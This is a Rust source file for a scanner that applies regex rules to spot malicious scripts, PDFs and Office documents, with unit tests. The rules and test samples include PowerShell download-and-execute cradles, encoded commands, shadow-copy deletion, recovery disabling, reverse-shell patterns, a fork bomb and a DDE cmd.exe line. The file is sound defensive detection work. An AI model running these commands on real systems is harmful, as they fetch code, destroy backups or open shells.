//! Byte-oriented regex rules for scripts, command lines, PDF and OOXML.
//!
//! All patterns are ASCII (`unicode(false)`), so they safely scan arbitrary
//! binary data and decoded views without UTF-8 assumptions. A `RegexSet` per
//! scope performs one combined pass over each view; individual regexes are only
//! compiled for rules that actually matched.

use regex::bytes::{Regex, RegexBuilder, RegexSet, RegexSetBuilder};
use std::sync::{LazyLock, OnceLock};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TextScope {
    Any,
    Pdf,
    Ooxml,
}

struct TextRuleDef {
    id: &'static str,
    pattern: &'static str,
    scope: TextScope,
}

use TextScope::*;

const DEFS: &[TextRuleDef] = &[
    TextRuleDef {
        id: "PS_ENCODED_COMMAND",
        pattern: r#"(?i)\b(powershell|pwsh)(\.exe)?["']?[^\r\n]{0,120}\s[-/](e|en|enc|encodedcommand)\s+[a-z0-9+/=]{20,}"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PS_DECODE_EXECUTE",
        pattern: r#"(?is)(frombase64string|convert::frombase64string).{0,240}?\b(iex|invoke-expression)\b|\b(iex|invoke-expression)\b.{0,240}?(frombase64string)"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PS_DOWNLOAD_EXEC",
        pattern: r#"(?is)(downloadstring|downloadfile|downloaddata|invoke-webrequest|invoke-restmethod|start-bitstransfer).{0,240}?(\biex\b|invoke-expression|start-process|\|\s*(iex|powershell|pwsh))|\b(iex|invoke-expression)\b.{0,240}?(downloadstring|downloadfile|downloaddata|invoke-webrequest|invoke-restmethod|start-bitstransfer)"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PS_AMSI_BYPASS",
        pattern: r#"(?i)(amsiinitfailed|amsiutils|amsiscanbuffer|amsi\.dll.{0,40}(bypass|patch))"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PS_DEFENDER_EXCLUSION",
        pattern: r#"(?i)add-mppreference[^\r\n]{0,100}-exclusion(path|process|extension|ipaddress|port)?"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PS_HIDDEN_WINDOW",
        pattern: r#"(?i)\b(powershell|pwsh)(\.exe)?["']?[^\r\n]{0,140}\s[-/]w(indowstyle)?\s+hidden\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PS_EXEC_POLICY_BYPASS",
        pattern: r#"(?i)\b(powershell|pwsh)(\.exe)?["']?[^\r\n]{0,160}\s[-/](exec|executionpolicy)\s+(bypass|unrestricted)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "LOLBIN_CERTUTIL",
        pattern: r#"(?i)\bcertutil(\.exe)?["']?[^\r\n]{0,100}\s-(urlcache|decode|decodehex)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "LOLBIN_BITSADMIN",
        pattern: r#"(?i)\bbitsadmin(\.exe)?["']?[^\r\n]{0,100}\s/transfer\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "LOLBIN_MSHTA_REMOTE",
        pattern: r#"(?i)\bmshta(\.exe)?["']?[^\r\n]{0,80}(https?://|javascript:|vbscript:)"#,
        scope: Any,
    },
    TextRuleDef {
        id: "LOLBIN_REGSVR32_SCROBJ",
        pattern: r#"(?i)\bregsvr32(\.exe)?["']?[^\r\n]{0,100}(scrobj\.dll|/i:https?://)"#,
        scope: Any,
    },
    TextRuleDef {
        id: "NET_PIPE_TO_SHELL",
        pattern: r#"(?is)\b(curl|wget)\b[^\r\n|]{0,180}\|\s*(sudo\s+)?(ba|z|k|da)?sh\b|\bbase64\s+(-d|--decode)[^\r\n|]{0,20}\|\s*(ba)?sh\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "REVERSE_SHELL_BASH",
        pattern: r#"(?i)/dev/(tcp|udp)/[a-z0-9.\-]+/\d+|\b(nc|ncat|netcat)(\.exe)?\b[^\r\n]{0,80}\s-[a-z]*e[a-z]*\s+(cmd(\.exe)?|/bin/(ba)?sh|powershell(\.exe)?)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "WSH_SCRIPT_RUN",
        pattern: r#"(?is)(new\s+activexobject\s*\(\s*["']wscript\.shell["']\s*\)|createobject\s*\(\s*["']wscript\.shell["']\s*\)|wscript\.shell)[^\r\n]{0,200}\.run\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "SCRIPT_HTTP_DROPPER",
        pattern: r#"(?is)(msxml2\.(xmlhttp|serverxmlhttp)|winhttp\.winhttprequest).{0,300}?(adodb\.stream|scripting\.filesystemobject)|(adodb\.stream|scripting\.filesystemobject).{0,300}?(msxml2\.(xmlhttp|serverxmlhttp)|winhttp\.winhttprequest)"#,
        scope: Any,
    },
    TextRuleDef {
        id: "SHADOW_COPY_DELETE",
        pattern: r#"(?i)\bvssadmin(\.exe)?["']?[^\r\n]{0,40}\bdelete\b[^\r\n]{0,40}\bshadows\b|\bwmic(\.exe)?["']?[^\r\n]{0,40}shadowcopy[^\r\n]{0,30}delete\b|\bwbadmin(\.exe)?["']?[^\r\n]{0,60}delete[^\r\n]{0,30}(catalog|backup|systemstatebackup)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "RECOVERY_DISABLE",
        pattern: r#"(?i)\bbcdedit(\.exe)?["']?[^\r\n]{0,100}(recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "DISK_WIPE_COMMAND",
        pattern: r#"(?i)\bdd\s+if=/dev/(zero|urandom)\s+of=/dev/|\bmkfs(\.[a-z0-9]+)?\s+/dev/|\bformat\s+[a-z]:\s*/[qfs]"#,
        scope: Any,
    },
    TextRuleDef {
        id: "RANSOM_NOTE_LANGUAGE",
        pattern: r#"(?i)(all\s+your\s+(important\s+)?files\s+(are|have\s+been)\s+encrypted|your\s+files\s+(are|have\s+been)\s+encrypted|to\s+decrypt\s+(your\s+)?files?.{0,60}(send|pay).{0,60}(bitcoin|btc|monero|xmr))"#,
        scope: Any,
    },
    TextRuleDef {
        id: "MIMIKATZ_MODULE",
        pattern: r#"(?i)(sekurlsa::(logonpasswords|wdigest|tspkg|kerberos|msv|dpapi)|lsadump::(sam|lsa|secrets|dcsync)|kerberos::golden|\bmimikatz\b)"#,
        scope: Any,
    },
    TextRuleDef {
        id: "CRYPTO_MINER_STRATUM",
        pattern: r#"(?i)\bstratum\+(tcp|ssl|tls)://"#,
        scope: Any,
    },
    TextRuleDef {
        id: "CRYPTO_MINER_NAME",
        pattern: r#"(?i)\b(xmrig|minergate|cpuminer|nicehashminer|coinhive)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "FORK_BOMB",
        pattern: r#":\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:"#,
        scope: Any,
    },
    TextRuleDef {
        id: "SECURITY_SERVICE_STOP",
        pattern: r#"(?i)\b(sc(\.exe)?\s+(stop|config|delete)|net\s+stop)\b[^\r\n]{0,50}\b(windefend|wscsvc|mpssvc|mpsvc|sharedaccess|sense|winfirewall|securityhealthservice)\b"#,
        scope: Any,
    },
    TextRuleDef {
        id: "SCHTASKS_CREATE",
        pattern: r#"(?i)\bschtasks(\.exe)?["']?[^\r\n]{0,80}/create\b[^\r\n]{0,160}"#,
        scope: Any,
    },
    TextRuleDef {
        id: "PDF_JAVASCRIPT",
        pattern: r#"(?i)/(javascript|js)\b"#,
        scope: Pdf,
    },
    TextRuleDef {
        id: "PDF_OPEN_ACTION_JS",
        pattern: r#"(?is)/(openaction|aa)\b.{0,300}?/(js|javascript)\b|/(js|javascript)\b.{0,300}?/(openaction|aa)\b"#,
        scope: Pdf,
    },
    TextRuleDef {
        id: "PDF_LAUNCH_ACTION",
        pattern: r#"(?i)/launch\b"#,
        scope: Pdf,
    },
    TextRuleDef {
        id: "PDF_EMBEDDED_FILE",
        pattern: r#"(?i)/embeddedfile\b"#,
        scope: Pdf,
    },
    TextRuleDef {
        id: "PDF_HEAP_SPRAY",
        pattern: r#"(?i)(%u[0-9a-f]{4}){16,}"#,
        scope: Pdf,
    },
    TextRuleDef {
        id: "PDF_SUSPICIOUS_JS",
        pattern: r#"(?i)(app\.launchurl|this\.exportdataobject|util\.printf|unescape\s*\(|eval\s*\(|app\.alert\s*\(\s*["']?(microsoft|adobe))"#,
        scope: Pdf,
    },
    TextRuleDef {
        id: "OOXML_DDE",
        pattern: r#"(?i)\b(ddeauto|dde:\w)"#,
        scope: Ooxml,
    },
];

#[derive(Debug, Clone)]
pub struct TextHit {
    pub rule_id: &'static str,
    pub offset: usize,
    pub len: usize,
    /// Number of matches in this view, capped at 8.
    pub occurrences: u8,
}

struct ScopeSet {
    set: RegexSet,
    /// Index into `DEFS` for each index in `set`.
    def_indices: Vec<usize>,
}

struct TextEngine {
    compiled: Vec<OnceLock<Regex>>,
    any: ScopeSet,
    pdf: ScopeSet,
    ooxml: ScopeSet,
}

static ENGINE: LazyLock<TextEngine> = LazyLock::new(build_engine);

fn build_set(scope: TextScope) -> ScopeSet {
    let mut patterns = Vec::new();
    let mut def_indices = Vec::new();
    for (i, def) in DEFS.iter().enumerate() {
        if def.scope == scope {
            patterns.push(def.pattern);
            def_indices.push(i);
        }
    }
    let set = RegexSetBuilder::new(&patterns)
        .unicode(false)
        .size_limit(32 * 1024 * 1024)
        .dfa_size_limit(8 * 1024 * 1024)
        .build()
        .unwrap_or_else(|e| panic!("invalid text rule set ({scope:?}): {e}"));
    ScopeSet { set, def_indices }
}

fn build_engine() -> TextEngine {
    TextEngine {
        compiled: (0..DEFS.len()).map(|_| OnceLock::new()).collect(),
        any: build_set(Any),
        pdf: build_set(Pdf),
        ooxml: build_set(Ooxml),
    }
}

fn run_scope(
    engine: &TextEngine,
    scope_set: &ScopeSet,
    bytes: &[u8],
    out: &mut Vec<TextHit>,
) {
    if bytes.is_empty() {
        return;
    }
    for local_idx in scope_set.set.matches(bytes).iter() {
        let def_idx = scope_set.def_indices[local_idx];
        let def = &DEFS[def_idx];
        let re = engine.compiled[def_idx].get_or_init(|| {
            RegexBuilder::new(def.pattern)
                .unicode(false)
                .size_limit(32 * 1024 * 1024)
                .dfa_size_limit(8 * 1024 * 1024)
                .build()
                .unwrap_or_else(|e| panic!("invalid individual regex {}: {e}", def.id))
        });
        let mut it = re.find_iter(bytes);
        if let Some(first) = it.next() {
            let occurrences = 1 + it.take(7).count();
            out.push(TextHit {
                rule_id: def.id,
                offset: first.start(),
                len: first.end().saturating_sub(first.start()).max(1),
                occurrences: occurrences as u8,
            });
        }
    }
}

/// Scan `bytes` with the Any scope plus optional PDF and OOXML scopes.
/// Results are ordered by rule declaration order, not by risk.
pub fn scan(bytes: &[u8], pdf: bool, ooxml: bool) -> Vec<TextHit> {
    let engine = &*ENGINE;
    let mut hits = Vec::new();
    run_scope(engine, &engine.any, bytes, &mut hits);
    if pdf {
        run_scope(engine, &engine.pdf, bytes, &mut hits);
    }
    if ooxml {
        run_scope(engine, &engine.ooxml, bytes, &mut hits);
    }
    hits.sort_by_key(|h| (h.offset, h.rule_id));
    hits
}

pub fn rule_count() -> usize {
    DEFS.len()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::rules;
    use std::collections::HashSet;

    #[test]
    fn every_text_rule_compiles_and_is_registered() {
        let engine = &*ENGINE; // forces compilation of every pattern
        assert_eq!(engine.any.def_indices.len() + engine.pdf.def_indices.len() + engine.ooxml.def_indices.len(), DEFS.len());
        let mut ids = HashSet::new();
        for def in DEFS {
            assert!(ids.insert(def.id), "duplicate text rule {}", def.id);
            let reg = rules::get(def.id);
            assert!(reg.weight > 0, "{} has no weight", def.id);
            assert!(
                RegexBuilder::new(def.pattern).unicode(false).build().is_ok(),
                "{} failed to compile",
                def.id
            );
        }
    }

    #[test]
    fn clean_text_produces_no_hits() {
        let hits = scan(b"Quarterly report\nRevenue grew 12% year over year.\n", false, false);
        assert!(hits.is_empty(), "{hits:?}");
    }

    #[test]
    fn detects_powershell_encoded_command() {
        let sample = b"powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
        let hits = scan(sample, false, false);
        assert!(hits.iter().any(|h| h.rule_id == "PS_ENCODED_COMMAND"));
    }

    #[test]
    fn detects_download_and_decode_patterns() {
        let sample = b"$c = New-Object Net.WebClient; IEX ($c.DownloadString('http://example.test/a'))";
        let hits = scan(sample, false, false);
        assert!(hits.iter().any(|h| h.rule_id == "PS_DOWNLOAD_EXEC"), "{hits:?}");

        let sample2 = b"IEX ([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String($blob)))";
        let hits2 = scan(sample2, false, false);
        assert!(hits2.iter().any(|h| h.rule_id == "PS_DECODE_EXECUTE"), "{hits2:?}");
    }

    #[test]
    fn detects_ransomware_commands() {
        let sample = b"vssadmin.exe delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled no\r\n";
        let hits = scan(sample, false, false);
        let ids: Vec<_> = hits.iter().map(|h| h.rule_id).collect();
        assert!(ids.contains(&"SHADOW_COPY_DELETE"), "{ids:?}");
        assert!(ids.contains(&"RECOVERY_DISABLE"), "{ids:?}");
    }

    #[test]
    fn detects_pdf_and_ooxml_scoped_rules_only_when_enabled() {
        let pdf = b"<< /OpenAction << /S /JavaScript /JS (app.launchURL('http://x')) >> >>";
        assert!(scan(pdf, false, false).is_empty());
        let hits = scan(pdf, true, false);
        let ids: Vec<_> = hits.iter().map(|h| h.rule_id).collect();
        assert!(ids.contains(&"PDF_JAVASCRIPT"), "{ids:?}");
        assert!(ids.contains(&"PDF_OPEN_ACTION_JS"), "{ids:?}");
        assert!(ids.contains(&"PDF_SUSPICIOUS_JS"), "{ids:?}");

        let dde = b"<w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe </w:instrText>";
        assert!(scan(dde, false, false).is_empty());
        assert!(scan(dde, false, true).iter().any(|h| h.rule_id == "OOXML_DDE"));
    }

    #[test]
    fn clean_powershell_is_not_flagged_as_cradle() {
        let sample = b"Get-ChildItem -Path C:\\Reports | Sort-Object Length | Select-Object -First 10\nWrite-Output 'done'";
        let hits = scan(sample, false, false);
        assert!(hits.is_empty(), "{hits:?}");
    }
}
